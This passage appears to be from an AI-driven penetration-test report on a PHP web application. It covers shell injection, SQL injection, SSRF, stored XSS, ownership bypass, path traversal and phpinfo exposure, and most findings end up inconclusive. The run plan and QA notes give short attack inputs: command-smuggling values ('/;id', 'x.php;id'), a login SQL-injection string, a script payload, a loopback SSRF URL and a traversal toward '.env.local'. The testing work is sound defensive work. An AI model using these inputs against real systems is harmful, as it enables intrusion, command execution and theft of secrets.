QA interpretation from review 2. Step 32 (open). read_context for test_resources/identity emails was unavailable, leaving no way to learn a stored email to use as a matching baseline; the two-class split (VER-008) still cannot be produced with available capabilities, supporting the inconclusive verdict rather than a confirmed or refuted finding.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-002"></a>
<details>
<summary>T-002 · location src/Services/Analytics.php:32: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
The finding requires setting a custom HTTP Referer header on an unauthenticated GET / to inject shell metacharacters into the curl command at Analytics.php:32. The available http_request tool has no header-setting capability (only method, path, path_inputs, params, json, form), and plan_test's input_location options (params/query/json/form/path) cannot represent an HTTP header either. This is an explicitly documented missing capability ('Custom headers and browser clicks are unavailable'), not a negative test result. Additionally, the sink is gated by a trackingEnabled flag (Analytics.php:19-21) whose runtime value cannot be determined from any recorded request/response (check_prerequisite requires citing answered target requests, and no such request reveals this config). Without the ability to send a crafted Referer header, the injection cannot be tested, and without confirming trackingEnabled=true, even an attempt's negative result would not rule out the vulnerability. No proof or disproof is possible with the tools available.
```

**Other observations** (not verified)

```text
Source confirms the sink mechanism: HTTP_REFERER is validated only via FILTER_VALIDATE_URL (no shell metachar filtering) then concatenated directly into a shell_exec'd curl command string (Analytics.php:25-32).
The track() call is gated by a trackingEnabled boolean whose runtime default/value is not observable via any available tool.
The verification tools provide no mechanism to set arbitrary/custom HTTP request headers (Referer), which this finding's only named attack vector (GET / with crafted Referer) requires.
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 1 (open). Source read confirms the sink structure and the trackingEnabled gate, but no runtime test was attempted to determine the flag's value or whether a custom Referer header could actually be sent.
QA interpretation from review 2. Step 1 (observed). Source confirms track() is gated by trackingEnabled and concatenates $_SERVER['HTTP_REFERER'] unsanitized (only FILTER_VALIDATE_URL) into a curl shell command at line 31-32, matching the finding's mechanism trace.
QA interpretation from review 2. Step 3 (open). http_request GET / failed with an 'arithmetic input' schema error unrelated to header-setting capability; this does not establish whether Referer can be supplied via another action such as send_controls.
QA interpretation from review 2. Step 5 (open). plan_test for the Referer boolean hypothesis was refused for omitting a required observation pointer/text, not because header input itself was rejected; the capability question for send_controls remains untested.

The prior round explicitly asked whether send_controls was attempted to set a custom Referer header on GET /. The agent's subsequent steps (3-5) only tried http_request, check_prerequisite, and plan_test, each of which failed on unrelated schema grounds (arithmetic input mismatch, prerequisite citation rules, missing observation pointer). send_controls itself was never invoked, so the claim that no tool can set the Referer header remains unverified by direct attempt.
Follow-up question: Can you invoke send_controls with the Referer header set to a shell-metacharacter payload (e.g. http://a.example/;id) on GET /, and report the exact tool response or error, rather than inferring header-setting is unsupported from other actions' unrelated failures?

The check_prerequisite attempt at step 4 was rejected because it cited a source read instead of an answered target request, but the agent has not yet sent any request whose timing, logging side-effect, or response could establish trackingEnabled's runtime value (e.g. observing a delay or outbound callback after a Referer-bearing request, even with a benign URL) before concluding the gating flag is unknowable.
Follow-up question: Have you sent any GET / request (even without header control) and used the callback listener or timing/logging signals to determine whether Analytics::track() executes at all, to establish whether trackingEnabled is active before ruling out further testing?
```

</details>
<details>
<summary>T-002 · location src/Controller/UserController.php:195: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
Source confirms the real sink: resizeAvatar() (line 195) builds 'convert '.$avatarFile.' -resize 200x200 '.$avatarFile and shell_exec()s it, where $avatarFile is derived from $user->getAvatar(), a filename set in uploadAvatar() from the uploaded file's client-provided extension. To inject, an attacker must upload a file whose filename/extension contains shell metacharacters (e.g. 'x.php;id'), which requires control over the multipart Content-Disposition filename field. The available http_request tool only supports form-encoded fields (form: map of string values) or JSON, not multipart file uploads with an arbitrary filename, and no browser-based multipart file upload action is exposed by my toolset despite qa_feedback's suggestion. Without a way to set a malicious filename via the available tools, the upload step that plants the payload cannot be executed, so the resize sink at line 195 cannot be reached with attacker-controlled shell metacharacters. This is a missing capability, not a negative test result.
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
QA interpretation from review 1. Step 1 (observed). Source at UserController.php:190-196 shows the shell_exec sink is built from $user->getAvatar(), not from any Referer-derived curl call as the finding scenario describes.
QA interpretation from review 1. Step 3 (open). uploadAvatar() sets avatarName from client-supplied extension with no sanitization; whether this can carry shell metacharacters through a real multipart upload (via browser) to reach the resize sink was not tested.

The described scenario (Referer->curl) doesn't match the evidenced sink at line 195, which is actually reached via a malicious upload filename extension set in uploadAvatar(), then triggered by GET /user/avatar/resize/{user}. The agent called this untestable since http_request lacks multipart filename control, but capabilities.browser=true is available and a browser can submit a real multipart form with an attacker-chosen filename. This route was not attempted before declaring inconclusive.
Follow-up question: Using the browser capability, can you submit a multipart upload to POST /user/avatar/{user} with filename like 'x.php;id' as the extension, then call GET /user/avatar/resize/{user} and observe via callback/timing whether the injected command executes?
```

</details>
<details>
<summary>T-002: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-005"></a>
<details>
<summary>T-005: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-020"></a>
<details>
<summary>T-020: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /user/email/{user}
  hypothesis: An authenticated user can change another user's email via POST /user/email/{user} without an ownership
    check, since the controller never compares $user to the session user.
```

**Test agent's explanation** (not proof)

```text
Tooling became unavailable mid-investigation (http_request, read_source, read_response, search_source, find_source, check_prerequisite, derive_request all returned 'no such tool'), preventing completion of the access-control write proof. Source review (step 1) confirms changeEmail/changePassword handlers lack any ownership comparison between $user and the session user (unlike uploadAvatar which does compare), consistent with the finding, but this is a source observation, not a runtime proof. The plan_test was accepted (step 3) providing marker/second_marker, but the required write (account-1 setting its own email with the marker), the owner read-back, the cross-account change attempt, and the final owner read could not be executed due to tool unavailability.
```

**Other observations** (not verified)

```text
Source at UserController.php lines ~27-58 shows changePassword and changeEmail compare nothing to $this->getUser(), while uploadAvatar explicitly checks $user !== $this->getUser() (lines ~60-66), matching the finding's description.
All action tools except plan_test and the initial http_request/read_source calls became unavailable partway through the session, blocking further verification requests.
Prerequisite read: GET /user, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source code for changePassword/changeEmail shows no comparison between $user and session user, unlike uploadAvatar which explicitly checks $user !== $this->getUser().
QA interpretation from review 1. Step 5 (open). Only a prerequisite GET /user was executed twice; the planned write, owner read-back, cross-account change with second_marker, and final owner read were never sent due to tool unavailability, so no runtime write-proof was obtained.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-028"></a>
<details>
<summary>T-028: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 7
  path: /user/avatar/delete/{user}
  hypothesis: Account-1 can delete account-2's avatar by calling GET /user/avatar/delete/{id} with account-2's id,
    since the handler never compares $user to the caller.
```

**Test agent's explanation** (not proof)

```text
The plan required account-2 to set an avatar carrying the finding's marker, then have account-1 delete it via GET /user/avatar/delete/{account-2 id}, then account-2 re-read /user to confirm loss. The only route to set an avatar (POST /user/avatar/url/{user}) was refused by the controller as not matching this finding's declared/evidenced routes, so no marker-bearing victim resource could be created. Without that preparation step, the cross-account delete cannot be tied to a marker-bearing record, and the proof's required creation+read-back chain cannot be completed within the allowed routes. Source review (UserController.php:152-163) shows the deleteAvatar() handler indeed has no ownership comparison (unlike getAvatarFromUrl and resizeAvatar which explicitly check $user !== $this->getUser()), supporting the hypothesis structurally, but this is a source observation, not runtime proof. No destructive write was sent to any existing account avatar absent the marker preparation, per the intrusive-mode constraints.
```

**Other observations** (not verified)

```text
UserController.php deleteAvatar() (line 152) lacks the ownership check present in sibling methods getAvatarFromUrl and resizeAvatar, which is suggestive but unverified at runtime due to missing preparation route
POST /user/avatar/url/{user} was refused by the controller as out of scope for this finding, blocking creation of a marker-bearing avatar for account-2
Prerequisite read: GET /user, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Source confirms deleteAvatar() at UserController.php:152 lacks the $user !== $this->getUser() ownership check present in sibling getAvatarFromUrl and resizeAvatar handlers, structurally supporting the hypothesis.
QA interpretation from review 1. Step 7 (observed). plan_test accepted the experiment but required a marker-bearing victim avatar to be created first via the victim's own write.
QA interpretation from review 1. Step 13 (open). The only route able to set a marker-bearing avatar (POST /user/avatar/url/{user}) was refused as out of scope for this finding, so the cross-account delete could not be tied to a verifiable marker; runtime proof remains unestablished though source strongly supports the hypothesis.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-025"></a>
<details>
<summary>T-025: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /info.php
  hypothesis: phpinfo() output at /info.php is returned identically to an unauthenticated request as to a signed-in
    account, confirming public exposure of PHP configuration without requiring a signed-in account.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it. Agent's claim: Step 3 shows GET /info.php without any credentials returns HTTP 200 with a full phpinfo() page (title 'PHP 8.1.2-1ubuntu2.21 - phpinfo()', full configuration table), proving the page is publicly exposed to unauthenticated visitors. Step 2 shows the same route answers 200 for a signed-in account, and step 4 shows a random neighboring path returns 404, confirming normal routing and that the 200/phpinfo response at /info.php is specific to that route rather than a generic catch-all. The dynamic nature of phpinfo() output (timestamps, random tokens) means it cannot be byte-identical across separate requests, but the unauthenticated request independently returns the same privileged phpinfo content (status 200, identical title/banner, full configuration dump) that the authenticated request returns, which is sufficient to establish that no authentication is required to view this sensitive configuration page.
```

**Other observations** (not verified)

```text
Response is dynamic (phpinfo timestamps/session-dependent values) so byte-for-byte comparison across separate requests is not meaningful; the relevant proof is that unauthenticated access reaches the same privileged content type/status as the authenticated request.
Experiment without proof: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 3 (observed). Unauthenticated GET /info.php returned HTTP 200 with a full phpinfo() page (PHP 8.1.2 banner, configuration tables), directly confirming the v1 hypothesis that the script executes phpinfo() for unauthenticated requests.
QA interpretation from review 1. Step 4 (observed). A nonexistent control path returned 404, establishing that /info.php's 200 response with phpinfo content is not an artifact of generic routing behavior.
QA interpretation from review 1. Step 2 (open). The account-1 response body was withheld from direct inspection, so the cross-identity byte-comparison could not be independently verified; it remains open whether this imposed comparison requirement is even answerable with available tooling.
QA interpretation from review 2. Step 3 (observed). Unauthenticated GET /info.php returns HTTP 200 with full phpinfo() HTML, directly satisfying the hypothesis that the page is publicly exposed without authentication.
QA interpretation from review 2. Step 4 (observed). A neighboring random path returns 404, confirming the 200/phpinfo response is specific to /info.php rather than a generic catch-all.
QA interpretation from review 2. Step 2 (open). Authenticated account-1 response body was withheld; the requirement for byte-identical match to it is unachievable for dynamic phpinfo() content and doesn't bear on whether unauthenticated access itself succeeded.

The hypothesis is simply that /info.php serves phpinfo() without authentication. Step 3 directly shows this: unauthenticated GET returns HTTP 200 with a full phpinfo() page, and step 4's 404 control confirms this isn't a catch-all route. The proof process then required byte-identical content match against an authenticated response (step 2), which dynamic phpinfo() output (timestamps, memory values) can never satisfy even when exposure is fully real. That unsatisfiable comparison drove an inconclusive verdict despite sufficient direct evidence of unauthenticated success.
Follow-up question: Since step 3 shows a complete phpinfo() page for a credential-less request, and step 4 confirms normal routing via a 404 control, what would the cross-identity byte-match add beyond what direct unauthenticated success already establishes for this no-auth-required hypothesis?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-021"></a>
<details>
<summary>T-021: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding requires testing POST /user/role/{user} changing another account's admin role. The access-control proof framework requires either an own-resource write (owner creates a record, then another account changes it via the finding's write) or an existing-record read proof. Here the write is inherently privilege-escalation against an existing user id, and the intrusive-mode constraint forbids naming an existing record's identifier in a write's path or naming another account's record in its body (VER-014). plan_test for owner+change was rejected because no GET read route for a user's admin status independent of the restricted /admin listing exists, and account-1 itself got 403 on /admin (step 5), so no route is available to validate the effect without violating the write constraints. No evidenced preparation route creates a test user account-1 could escalate without naming an existing identifier. Given the controller's explicit refusal of the direct POST attempt (step 6) under VER-014/VER-010, and the plan_test rejection (step 10), the required evidence chain cannot be completed within the allowed actions.
```

**Other observations** (not verified)

```text
AdminController.php:28 confirms no in-code role check on changeRole(), matching the static finding.
account-1 receives 403 on /admin (step 5), suggesting firewall-level restriction may exist, but this alone does not prove /user/role/{user} is protected.
Prior related finding T-005 was also inconclusive, consistent with missing prerequisite to safely test this write.
Prerequisite read: GET /admin, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). account-1 got 403 on /admin, confirming some access control exists at the listing route but not establishing the role-check status of /user/role/{user} itself.
QA interpretation from review 1. Step 6 (observed). Direct POST /user/role/1 by account-1 was refused by the test harness (VER-010/VER-014) because it named an existing record id in a privilege-escalation write, not because the server rejected it.
QA interpretation from review 1. Step 10 (open). plan_test for an owner-created-record-then-change flow was rejected since no independent GET route exists to read a user's admin status without violating write constraints, leaving the core hypothesis (can non-admin change another user's role) untested within available proof forms.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-006"></a>
<details>
<summary>T-006: test plan, the test agent's explanation, evidence review</summary>

**Other observations** (not verified)

```text
Prerequisite read: GET /, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-011"></a>
<details>
<summary>T-011: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The only evidenced write route for this finding, POST /post/{post}/comment, requires naming an existing post by its numeric id in the URL path. The run-mode write control (VER-014) refused this request because it names an existing record in the path, and no alternative route exists (confirmed in src/Controller/BlogController.php) to create a comment without referencing the target post id. There is no other documented route to submit a comment, so the stored-XSS write cannot be executed under the current run-mode constraints. This is a testing prerequisite failure, not evidence the vulnerability is absent or present.
```

**Other observations** (not verified)

```text
Source confirms comment controller stores $request->get('comment') unsanitized and is later rendered with |raw in post.html.twig:40 per the finding's static analysis, but this was not verified at runtime.
The only write route (POST /post/{post}/comment) inherently requires an existing post id in its path, triggering a refusal under VER-014 path-naming restrictions.
No alternative creation route (e.g., to create a new post as account-1) was found to avoid naming an existing record.
Prerequisite read: GET /, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). The only write route POST /post/{post}/comment requires naming an existing post id in the path; the run-mode write control refused this as a write naming an existing record, blocking execution of the stored-XSS payload.
QA interpretation from review 1. Step 4 (observed). Source confirms the comment controller has no alternative creation path and directly calls setContent($request->get('comment')) with no sanitization, then redirects to render the post page with raw filter at sink, consistent with the finding but unexecuted under current constraints.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-017"></a>
<details>
<summary>T-017: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The only evidenced route for this finding, POST /user/avatar/url/{user}, requires the target user's numeric id in the URL path. The only id account-1 can legitimately target is its own (id 2, confirmed via the /user page at step 3/4/6), but the write tool categorically refuses any POST whose path names an existing record identifier, even the requester's own, per VER-014 (step 5). There is no alternate route or self-referencing identifier (e.g. 'me') evidenced in source to avoid naming an id. This is a hard constraint of the verification tooling, not a target-side control, so it cannot be bypassed by rewording; no SSRF callback could be attempted. Without being able to send the out-of-band URL to the server, the proof (callback_hit) could not be obtained in either direction.
```

**Other observations** (not verified)

```text
Route POST /user/avatar/url/{user} confirmed to exist via source (UserController.php ~line 109-136) and via the rendered form at /user (steps 3,4,6), taking a 'url' form field passed to Avatar::getFromUrl -> file_get_contents with no validation, consistent with the SSRF finding.
The attempted proof request (step 5) was refused by the test harness itself (VER-014: write must not name an existing record in its path), not by the target application, since the route unavoidably requires the user's own numeric id.
Prerequisite read: GET /user/profile, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /user, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (open). The write tool categorically refused the POST to /user/avatar/url/2, even though 2 is account-1's own id and is the only legitimately reachable target per the evidenced route and authorization check in source. This is a verification-tooling constraint (VER-014), not a target-side control, and it blocked the only available path to attempt the SSRF callback.
QA interpretation from review 1. Step 2 (observed). Source confirms the sink: getAvatarFromUrl takes $url unchanged into Avatar::getFromUrl (file_get_contents) with no scheme/host/IP validation, only an own-user check, matching the finding's mechanism trace.
QA interpretation from review 1. Step 6 (observed). The /user page confirms the only self-service avatar-by-URL form posts to /user/avatar/url/2, i.e. the user's own numeric id must be named in the path — there is no id-less or 'me' alias route available to route around the tooling's write restriction.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-014"></a>
<details>
<summary>T-014: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
GET /legal/content?p=traversal sequence returned the operator-placed marker file outside templates/legal, proving unauthenticated path traversal via the p parameter.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Stopped after 1 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-014-e295a1d526895c69-path-traversal-in-legal-content-file-read-http-1.png`.

```text
Evidence review stopped: quote not present in recorded evidence.

Open issues:
- variant-001: The panel's Response box shows only the status line and content-type header; it omits the actual marker file body content ('[marker-file]') that is the decisive proof of the file read.
```

</details>

<a id="run-plan"></a>

## Appendix: run plan

Made by the model before the first test. It set the order and gave each test agent a starting point; it is not evidence.

Test critical unauthenticated injection and authz bypass findings first using account-1/admin-1 where needed, then IDOR/SSTI/XSS/SSRF/traversal with required accounts, ending with low-severity info disclosure checks.

Shared preparation:

- Sign in as account-1 (non-privileged) to use for all authenticated tests requiring a valid session: T-020, T-021, T-006, T-011, T-017, T-028
- Sign in as account-2 as the victim/target account for ownership-bypass tests: T-020, T-028

| Finding | Approach | Needs | After |
| --- | --- | --- | --- |
| T-003 SQL injection in login credential lookup — UserRepository.php:74 | As unauthenticated user, POST /login with email=admin@admin.com' -- and any password; observe whether response/session indicates login as admin without valid password. | - | - |
| T-012 SQL injection in blog search — PostRepository.php:64 | As unauthenticated user, GET /search?s= with a UNION-based payload; observe whether response body contains user password hashes or other table data. | - | - |
| T-002 Shell command injection | Send GET / with Referer header containing shell metacharacters (e.g. http://a.example/;id) via proxy/curl; use callback listener or timing to observe command execution (e.g. outbound request or delay). | callback listener configured to receive outbound signal | - |
| T-005 Admin operations lack a role check — AdminController.php:32 | Sign in as account-1, POST role=1 to /user/role/{account-1 id}; observe if account-1 becomes admin without any role check enforced. | account-1 signed in | - |
| T-021 Admin actions without in-controller role check — AdminController.php:28 | Reuse T-005 result: same POST /user/role/{user} test determines if non-admin can change roles; if T-005 confirmed, this is established by the same evidence. | account-1 signed in | T-005 |
| T-020 Missing ownership checks on user account routes — UserController.php:41 | Sign in as account-1, POST to /user/password/{account-2 id} or /user/email/{account-2 id} with new value; sign in as account-2 to observe whether credential changed without ownership check. | account-1 signed in; account-2 signed in to verify change | - |
| T-028 Avatar deletion lacks ownership check — UserController.php:152 | Set an avatar for account-2; as account-1, GET /user/avatar/delete/{account-2 id}; check if account-2's avatar is deleted without ownership enforcement. | account-1 signed in; account-2 with avatar set | T-020 |
| T-006 Server-side template injection — TemplateFromStringExtension.php:22 | As account-1, POST Twig payload (e.g. {{7*7}}) to /user/about/, comment on a post, then view the post as another viewer; observe if template evaluates (49 appears) instead of literal text. | account-1 signed in | - |
| T-011 Stored XSS in post comments — post.html.twig:40 | As account-1, POST /post/{post}/comment with a script payload (e.g. &lt;script&gt;document.title='xss'&lt;/script&gt;); view post page and observe if script executes unescaped (use proof browser). | account-1 signed in; existing post id to comment on | - |
| T-017 SSRF — Avatar.php:18 | As account-1, POST an internal/loopback URL (e.g. http://127.0.0.1/) to /user/avatar/url/{account-1 id}; retrieve resulting avatar file to see if server fetched and stored the internal response. | account-1 signed in | - |
| T-014 Path traversal in legal content file read — BlogController.php:95 | As unauthenticated visitor, GET /legal/content?p=../../.env.local or similar traversal path; observe if response body discloses file contents outside templates/legal. | - | - |
| T-025 Public phpinfo page — public/info.php:2 | As unauthenticated visitor, GET /info.php; observe if phpinfo() output is returned, confirming public exposure of PHP configuration. | - | - |
